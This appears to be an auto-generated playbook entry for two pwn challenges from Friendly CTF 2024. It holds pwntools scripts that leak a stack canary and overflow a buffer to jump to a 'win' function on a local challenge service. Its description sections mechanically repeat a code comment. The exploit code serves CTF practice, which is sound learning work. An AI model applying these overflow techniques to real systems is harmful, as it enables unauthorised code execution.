# canary1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CDDD6D9616BA24F2`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Pwn/canary1/solve.py
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/canary1/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

another way to do it canary_value=u64(b"\x00"+leak) print(hex(canary_value)) p.sendline(b"a"*0x18+p64(canary_value)+b"a"*8+p64(win))

## Concept

another way to do it canary_value=u64(b"\x00"+leak) print(hex(canary_value)) p.sendline(b"a"*0x18+p64(canary_value)+b"a"*8+p64(win))

## Objective

Use the documented ret2win4 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- canary1
- binary_exploitation
- ret2win4

## Tools

pwntools

## Phases

### analysis: Review the documented script

another way to do it canary_value=u64(b"\x00"+leak) print(hex(canary_value)) p.sendline(b"a"*0x18+p64(canary_value)+b"a"*8+p64(win))

**Expected:** The script's inputs and assumptions match the target.

### exploitation: canary1

Run the documented canary1 script with challenge-specific values.

```python
from pwn import *

p=remote("localhost",10001)

win=0x00000000004013ef
p.sendline(b"a"*0x18)  # win+77 & 0xff gets the first byte of the adress we want to jump to 

p.recvuntil(b"a"*0x18+b"\n")
leak=p.recv(7)

p.sendline(b"a"*0x18+b"\x00"+leak+b"b"*8+p64(win))

#another way to do it 
#canary_value=u64(b"\x00"+leak)
#print(hex(canary_value))
#p.sendline(b"a"*0x18+p64(canary_value)+b"a"*8+p64(win))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

another way to do it p.sendline(b"a"*0x18+p64(vuln)+p64(win))

**Expected:** The script's inputs and assumptions match the target.

### exploitation: ret2win4

Run the documented ret2win4 script with challenge-specific values.

```python
from pwn import *

p=remote("localhost",10001)

win=0x00000000004013e0
vuln=0x0000000000401481
p.sendline(b"a"*0x18+p64(vuln))  # win+77 & 0xff gets the first byte of the adress we want to jump to 

p.sendline(b"a"*0x18+p64(win)) # we overflow again (now restart is 2) to win

#another way to do it 
#p.sendline(b"a"*0x18+p64(vuln)+p64(win))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Pwn/canary1/solve.py`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/canary1/solve.py
- Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/ret2win4/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
